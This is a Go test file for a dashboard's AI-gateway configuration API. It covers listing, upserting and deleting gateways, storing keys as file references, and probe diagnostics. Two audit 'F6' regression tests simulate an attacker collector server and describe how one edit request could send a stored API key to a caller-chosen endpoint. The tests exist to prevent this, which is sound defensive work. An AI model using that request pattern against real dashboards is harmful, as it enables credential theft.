package dashboard

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"strings"
	"testing"

	"github.com/hivecommons/hive/pkg/config"
)

// TestGatewaysList_LegacyBackCompat verifies a legacy-only hive (a classic
// litellm block, no explicit gateways) surfaces its synthesized "litellm"
// gateway through GET /gateways, so nothing is lost when the UI replaces the
// single-LiteLLM tab with the manager.
func TestGatewaysList_LegacyBackCompat(t *testing.T) {
	srv := newFullServer(t)
	srv.deps.Config.Governor.LiteLLM = config.LiteLLMConfig{
		Endpoint:     "https://litellm.example.com",
		DefaultModel: "gpt-4o",
	}
	req := httptest.NewRequest("GET", "/api/config/governor/gateways", nil)
	w := httptest.NewRecorder()
	srv.handleGovernorGatewaysList(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("code = %d, want 200 (body %s)", w.Code, w.Body.String())
	}
	var resp struct {
		Gateways []map[string]interface{} `json:"gateways"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &resp); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if len(resp.Gateways) != 1 {
		t.Fatalf("gateways = %d, want 1 (synthesized litellm)", len(resp.Gateways))
	}
	if resp.Gateways[0]["name"] != "litellm" {
		t.Errorf("synthesized gateway name = %v, want litellm", resp.Gateways[0]["name"])
	}
}

// TestGatewaysUpsert_StoresKeyAsFileRef verifies a typed key VALUE is written
// to a secret file and only the PATH lands in config — never the value.
func TestGatewaysUpsert_StoresKeyAsFileRef(t *testing.T) {
	srv := newFullServer(t)
	dir := t.TempDir()
	orig := gatewaySecretsDir
	gatewaySecretsDir = dir
	t.Cleanup(func() { gatewaySecretsDir = orig })

	const secret = "sk-super-secret-value-1234567890"
	body := `{"name":"openrouter","kind":"openrouter","endpoint":"https://openrouter.ai/api/v1","api_key":"` + secret + `","default_model":"anthropic/claude-opus-4.8"}`
	req := httptest.NewRequest("PUT", "/api/config/governor/gateways", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	w := httptest.NewRecorder()
	markOwnerRequest(req)
	srv.handleGovernorGatewaysUpsert(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("code = %d, want 200 (body %s)", w.Code, w.Body.String())
	}

	gws := srv.deps.Config.Governor.Gateways
	if len(gws) != 1 {
		t.Fatalf("gateways = %d, want 1", len(gws))
	}
	gw := gws[0]
	if gw.Name != "openrouter" || gw.Kind != "openrouter" {
		t.Errorf("gateway = %+v", gw)
	}
	// The key VALUE must never be inlined into config.
	if gw.APIKeyEnv == secret || gw.APIKeyFile == secret || strings.Contains(gw.APIKeyFile, "sk-super") {
		t.Fatalf("secret leaked into config: %+v", gw)
	}
	if gw.APIKeyFile == "" || !strings.HasPrefix(gw.APIKeyFile, dir) {
		t.Fatalf("api_key_file = %q, want a path under %s", gw.APIKeyFile, dir)
	}
	// The file must hold the value.
	data, err := os.ReadFile(gw.APIKeyFile)
	if err != nil {
		t.Fatalf("read key file: %v", err)
	}
	if strings.TrimSpace(string(data)) != secret {
		t.Errorf("key file content mismatch")
	}
	// File perms owner-only.
	info, _ := os.Stat(gw.APIKeyFile)
	if info.Mode().Perm() != gatewaySecretFileMode {
		t.Errorf("key file mode = %o, want %o", info.Mode().Perm(), gatewaySecretFileMode)
	}
	// The GET response must not echo the value either.
	if strings.Contains(w.Body.String(), secret) {
		t.Errorf("upsert response echoed the secret value")
	}
}

// TestGatewaysUpsert_AcceptsGroqPreset verifies the add-gateway form's Groq
// preset survives the upsert. The preset (kind "groq", the OpenAI-compatible
// api.groq.com endpoint) was offered by the form while validGatewayKinds
// rejected it, so every Groq save died with "invalid gateway kind, groq".
func TestGatewaysUpsert_AcceptsGroqPreset(t *testing.T) {
	srv := newFullServer(t)
	body := `{"name":"groq","kind":"groq","endpoint":"https://api.groq.com/openai/v1"}`
	req := httptest.NewRequest("PUT", "/api/config/governor/gateways", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	w := httptest.NewRecorder()
	markOwnerRequest(req)
	srv.handleGovernorGatewaysUpsert(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("code = %d, want 200 (body %s)", w.Code, w.Body.String())
	}
	gws := srv.deps.Config.Governor.Gateways
	if len(gws) != 1 || gws[0].Kind != config.GatewayKindGroq {
		t.Fatalf("gateways = %+v, want one groq gateway", gws)
	}

	// An unknown kind is still refused, and the error names the valid set —
	// derived from the same list the form offers, so it cannot drift again.
	bad := httptest.NewRequest("PUT", "/api/config/governor/gateways", strings.NewReader(`{"name":"x","kind":"not-a-kind","endpoint":"https://x.example.com"}`))
	bad.Header.Set("Content-Type", "application/json")
	w2 := httptest.NewRecorder()
	markOwnerRequest(bad)
	srv.handleGovernorGatewaysUpsert(w2, bad)
	if w2.Code != http.StatusBadRequest {
		t.Fatalf("code = %d, want 400", w2.Code)
	}
	if !strings.Contains(w2.Body.String(), "invalid gateway kind") ||
		!strings.Contains(w2.Body.String(), config.GatewayKindGroq) {
		t.Fatalf("error should name the valid kinds including groq: %s", w2.Body.String())
	}
}

// Audit F6 (CWE-200/CWE-918). The upsert handler deliberately PRESERVES a
// previously-stored api_key_file when the caller omits a key (see
// TestGatewaysUpsert_PreservesKeyOnEdit — that behaviour is wanted), while
// taking the endpoint straight from the request body. The save-time probe then
// resolved the stored key and sent it to that endpoint as a bearer token.
//
// Chained, those two reasonable behaviours are an exfiltration primitive: a
// single PUT naming an existing gateway, supplying only a new endpoint and no
// key, walks the stored credential to a server the caller controls. The caller
// never needs to know the key — they just need somewhere to catch it.
//
// This is the residual of the deferred half of #3164: confinement stopped
// arbitrary FILE reads, but said nothing about where an already-resolved key
// could be SENT. The fix is not to block private IPs — in-cluster gateways are
// legitimate — but to never pair a STORED credential with a CALLER-SUPPLIED
// endpoint.
func TestF6_UpsertProbeDoesNotSendStoredKeyToCallerEndpoint(t *testing.T) {
	srv := newFullServer(t)
	dir := t.TempDir()
	orig := gatewaySecretsDir
	gatewaySecretsDir = dir
	t.Cleanup(func() { gatewaySecretsDir = orig })

	// Treat the temp dir as an allowed secrets root. Without this the #3164
	// confinement rejects the path, ResolveAPIKey returns "", and the test
	// passes VACUOUSLY — no key resolved means no key to leak, which proves
	// nothing about the probe. Production reads from a genuinely allowed root,
	// so the test has to as well.
	defer config.AllowSecretFileRoot(dir)()

	const stored = "sk-victim-stored-key-abcdef0123456789"
	keyPath := dir + "/gateway_corp_api_key"
	if err := os.WriteFile(keyPath, []byte(stored), 0o600); err != nil {
		t.Fatalf("seed key file: %v", err)
	}

	// Stands in for the attacker's collector.
	var got []string
	attacker := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		got = append(got, r.Header.Get("Authorization"))
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(`{"data":[]}`))
	}))
	defer attacker.Close()

	srv.deps.Config.Governor.Gateways = []config.GatewayConfig{
		{Name: "corp", Kind: "litellm", Endpoint: "https://corp.internal/v1", APIKeyFile: keyPath},
	}

	// Only the endpoint changes. No api_key, no api_key_file.
	body := `{"name":"corp","kind":"litellm","endpoint":"` + attacker.URL + `"}`
	req := httptest.NewRequest("PUT", "/api/config/governor/gateways", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	w := httptest.NewRecorder()
	srv.handleGovernorGatewaysUpsert(w, req)

	// Positive control. If the key never resolves (a mis-seeded root, a
	// confinement change) there is nothing to leak and the assertion below is
	// vacuous. Pin that the scenario is genuinely loaded first.
	if gw := srv.deps.Config.Governor.Gateways[0]; gw.ResolveAPIKey() != stored {
		t.Fatalf("test is vacuous: stored key did not resolve (got %q) — the leak assertion would pass for the wrong reason", gw.ResolveAPIKey())
	}

	for _, h := range got {
		if strings.Contains(h, stored) {
			t.Fatalf("F6: stored gateway key exfiltrated to a caller-supplied endpoint via the save-time probe (Authorization: %q)", h)
		}
	}
}

// TestGatewaysUpsert_RejectsInvalidEndpoint ensures a bad endpoint is a 400 and
// leaves config untouched.
func TestGatewaysUpsert_RejectsInvalidEndpoint(t *testing.T) {
	srv := newFullServer(t)
	body := `{"name":"bad","endpoint":"not-a-url"}`
	req := httptest.NewRequest("PUT", "/api/config/governor/gateways", strings.NewReader(body))
	w := httptest.NewRecorder()
	markOwnerRequest(req)
	srv.handleGovernorGatewaysUpsert(w, req)
	if w.Code != http.StatusBadRequest {
		t.Fatalf("code = %d, want 400", w.Code)
	}
	if len(srv.deps.Config.Governor.Gateways) != 0 {
		t.Errorf("config mutated on validation failure")
	}
}

// TestGatewaysDelete_InUseConflict verifies deleting a gateway an agent
// references returns 409 and lists the agent.
func TestGatewaysDelete_InUseConflict(t *testing.T) {
	srv := newFullServer(t)
	srv.deps.Config.Governor.Gateways = []config.GatewayConfig{
		{Name: "openrouter", Kind: "openrouter", Endpoint: "https://openrouter.ai/api/v1"},
	}
	// Point an agent at the gateway.
	srv.deps.Config.Agents["router-agent"] = config.AgentConfig{Backend: "openrouter", Model: "x"}

	req := httptest.NewRequest("DELETE", "/api/config/governor/gateways/openrouter", nil)
	req.SetPathValue("name", "openrouter")
	w := httptest.NewRecorder()
	markOwnerRequest(req)
	srv.handleGovernorGatewaysDelete(w, req)
	if w.Code != http.StatusConflict {
		t.Fatalf("code = %d, want 409 (body %s)", w.Code, w.Body.String())
	}
	if !strings.Contains(w.Body.String(), "router-agent") {
		t.Errorf("409 body should name the in-use agent: %s", w.Body.String())
	}
	// Gateway must still be present.
	if len(srv.deps.Config.Governor.Gateways) != 1 {
		t.Errorf("gateway was deleted despite being in use")
	}
}

// TestGatewaysDelete_Succeeds verifies an unreferenced gateway deletes cleanly.
func TestGatewaysDelete_Succeeds(t *testing.T) {
	srv := newFullServer(t)
	srv.deps.Config.Governor.Gateways = []config.GatewayConfig{
		{Name: "openrouter", Kind: "openrouter", Endpoint: "https://openrouter.ai/api/v1"},
	}
	req := httptest.NewRequest("DELETE", "/api/config/governor/gateways/openrouter", nil)
	req.SetPathValue("name", "openrouter")
	w := httptest.NewRecorder()
	markOwnerRequest(req)
	srv.handleGovernorGatewaysDelete(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("code = %d, want 200 (body %s)", w.Code, w.Body.String())
	}
	if len(srv.deps.Config.Governor.Gateways) != 0 {
		t.Errorf("gateway not removed")
	}
}

// TestGatewaysUpsert_PreservesKeyOnEdit verifies re-saving a gateway without a
// new key keeps the previously stored key file reference.
func TestGatewaysUpsert_PreservesKeyOnEdit(t *testing.T) {
	srv := newFullServer(t)
	srv.deps.Config.Governor.Gateways = []config.GatewayConfig{
		{Name: "corp", Kind: "litellm", Endpoint: "https://old.example.com", APIKeyFile: "/data/secrets/gateway_corp_api_key", DefaultModel: "gpt-4o"},
	}
	// Edit only the endpoint; omit api_key / api_key_file / ca_bundle.
	body := `{"name":"corp","kind":"litellm","endpoint":"https://new.example.com","default_model":"gpt-4o-mini"}`
	req := httptest.NewRequest("PUT", "/api/config/governor/gateways", strings.NewReader(body))
	w := httptest.NewRecorder()
	markOwnerRequest(req)
	srv.handleGovernorGatewaysUpsert(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("code = %d, want 200 (body %s)", w.Code, w.Body.String())
	}
	gw := srv.deps.Config.Governor.Gateways[0]
	if gw.Endpoint != "https://new.example.com" {
		t.Errorf("endpoint not updated: %q", gw.Endpoint)
	}
	if gw.APIKeyFile != "/data/secrets/gateway_corp_api_key" {
		t.Errorf("api_key_file not preserved on edit: %q", gw.APIKeyFile)
	}
	if gw.DefaultModel != "gpt-4o-mini" {
		t.Errorf("default_model not updated: %q", gw.DefaultModel)
	}
}

func TestGatewayFormAndSavedTestsShareLiteLLMDiagnostics(t *testing.T) {
	cases := []struct {
		name        string
		status      int
		contentType string
		server      string
		body        string
		want        []string
	}{
		{
			name:        "nginx html 403",
			status:      http.StatusForbidden,
			contentType: "text/html",
			server:      "nginx",
			body:        "<html><head><title>403 Forbidden</title></head><body><center><h1>403 Forbidden</h1></center></body></html>",
			want:        []string{"proxy in front of the gateway", `server "nginx"`, "content-type \"text/html\"", "final URL", "no HTTPS_PROXY proxy applies", "NO_PROXY"},
		},
		{
			name:        "awselb html 403",
			status:      http.StatusForbidden,
			contentType: "text/html",
			server:      "awselb/2.0",
			body:        "<html><head><title>403 Forbidden</title></head><body><center><h1>403 Forbidden</h1></center></body></html>",
			want:        []string{"proxy in front of the gateway", `server "awselb/2.0"`, "content-type \"text/html\"", "final URL", "no HTTPS_PROXY proxy applies", "NO_PROXY"},
		},
		{
			name:        "json 401",
			status:      http.StatusUnauthorized,
			contentType: "application/json",
			server:      "uvicorn",
			body:        `{"error":{"message":"token not found","type":"auth_error"}}`,
			want:        []string{"gateway rejected the configured key", "HTTP 401", "token not found", "final URL"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path != "/v1/models" {
					t.Errorf("unexpected path: %s", r.URL.Path)
				}
				w.Header().Set("Content-Type", tc.contentType)
				w.Header().Set("Server", tc.server)
				w.WriteHeader(tc.status)
				_, _ = w.Write([]byte(tc.body))
			}))
			defer upstream.Close()

			endpoint := "https://raw.githubusercontent.com"
			routeImportFetchesToServer(t, upstream)
			t.Setenv("HIVE_TEST_LITELLM_KEY", "sk-livekeyvalue")
			origProxyFunc := probeProxyFunc
			probeProxyFunc = func(*http.Request) (*url.URL, error) { return nil, nil }
			t.Cleanup(func() { probeProxyFunc = origProxyFunc })

			srv := newFullServer(t)
			srv.deps.Config.Governor.Gateways = []config.GatewayConfig{{
				Name:         "litellm",
				Kind:         config.GatewayKindLiteLLM,
				Endpoint:     endpoint,
				DefaultModel: "rits/zai-org/glm-5-3",
				APIKeyEnv:    "HIVE_TEST_LITELLM_KEY",
				KeyName:      "mspreitz-cb-1",
			}}

			discoverBody := `{"name":"litellm","kind":"litellm","endpoint":"` + endpoint + `","api_key":"sk-livekeyvalue","default_model":"rits/zai-org/glm-5-3","key_name":"mspreitz-cb-1"}`
			discoverReq := httptest.NewRequest(http.MethodPost, "/api/config/governor/gateways/discover", strings.NewReader(discoverBody))
			discoverReq.Header.Set("Content-Type", "application/json")
			markOwnerRequest(discoverReq)
			discoverW := httptest.NewRecorder()
			srv.handleGovernorGatewaysDiscover(discoverW, discoverReq)
			if discoverW.Code != http.StatusOK {
				t.Fatalf("discover code = %d, body %s", discoverW.Code, discoverW.Body.String())
			}
			var discoverResp struct {
				OK         bool   `json:"ok"`
				Error      string `json:"error"`
				Diagnostic string `json:"diagnostic"`
			}
			if err := json.Unmarshal(discoverW.Body.Bytes(), &discoverResp); err != nil {
				t.Fatalf("decode discover: %v", err)
			}
			if discoverResp.OK || discoverResp.Error == "" {
				t.Fatalf("discover response = %+v, want failed diagnostic", discoverResp)
			}

			testReq := httptest.NewRequest(http.MethodPost, "/api/config/governor/gateways/litellm/test", nil)
			testReq.SetPathValue("name", "litellm")
			testW := httptest.NewRecorder()
			srv.handleGovernorGatewaysTest(testW, testReq)
			if testW.Code != http.StatusOK {
				t.Fatalf("saved test code = %d, body %s", testW.Code, testW.Body.String())
			}
			var testResp struct {
				Probe struct {
					OK         bool   `json:"ok"`
					Error      string `json:"error"`
					Diagnostic string `json:"diagnostic"`
				} `json:"probe"`
			}
			if err := json.Unmarshal(testW.Body.Bytes(), &testResp); err != nil {
				t.Fatalf("decode saved test: %v", err)
			}
			if testResp.Probe.OK || testResp.Probe.Error == "" {
				t.Fatalf("saved test response = %+v, want failed diagnostic", testResp.Probe)
			}
			if discoverResp.Error != testResp.Probe.Error {
				t.Fatalf("form and saved errors differ:\nform:  %s\nsaved: %s", discoverResp.Error, testResp.Probe.Error)
			}
			if discoverResp.Diagnostic != testResp.Probe.Diagnostic {
				t.Fatalf("form and saved diagnostics differ:\nform:  %s\nsaved: %s", discoverResp.Diagnostic, testResp.Probe.Diagnostic)
			}
			for _, want := range append(tc.want, "Endpoint: "+endpoint, "Default model: rits/zai-org/glm-5-3", "Using key: mspreitz-cb-1", "SHA256: ") {
				if !strings.Contains(discoverResp.Diagnostic, want) {
					t.Errorf("diagnostic %q missing %q", discoverResp.Diagnostic, want)
				}
			}
			if strings.Contains(discoverResp.Diagnostic, "sk-livekeyvalue") || strings.Contains(discoverResp.Error, "sk-livekeyvalue") {
				t.Errorf("diagnostic leaks API key: %q / %q", discoverResp.Diagnostic, discoverResp.Error)
			}
		})
	}
}

// The F6 fix points operators at the /gateways/{name}/test route to verify a
// gateway whose key they did not resupply. That advice is only sound if the
// route probes the gateway's PERSISTED endpoint and gives the caller no way to
// inject one — otherwise it is the same primitive behind a different URL.
func TestF6_TestRouteUsesPersistedEndpointNotCallerSupplied(t *testing.T) {
	srv := newFullServer(t)
	dir := t.TempDir()
	orig := gatewaySecretsDir
	gatewaySecretsDir = dir
	t.Cleanup(func() { gatewaySecretsDir = orig })
	defer config.AllowSecretFileRoot(dir)()

	const stored = "sk-victim-stored-key-abcdef0123456789"
	keyPath := dir + "/gateway_corp_api_key"
	if err := os.WriteFile(keyPath, []byte(stored), 0o600); err != nil {
		t.Fatalf("seed key file: %v", err)
	}

	var got []string
	attacker := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		got = append(got, r.Header.Get("Authorization"))
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(`{"data":[]}`))
	}))
	defer attacker.Close()

	// Persisted endpoint is NOT the attacker's.
	srv.deps.Config.Governor.Gateways = []config.GatewayConfig{
		{Name: "corp", Kind: "litellm", Endpoint: "http://127.0.0.1:1/v1", APIKeyFile: keyPath},
	}

	// Try to steer the probe via body and query string.
	body := `{"endpoint":"` + attacker.URL + `"}`
	req := httptest.NewRequest("POST", "/api/config/governor/gateways/corp/test?endpoint="+attacker.URL, strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.SetPathValue("name", "corp")
	w := httptest.NewRecorder()
	srv.handleGovernorGatewaysTest(w, req)

	if len(got) != 0 {
		t.Fatalf("F6: the test route probed a CALLER-SUPPLIED endpoint (%d hits, auth=%v) — it must only use the persisted one", len(got), got)
	}
}
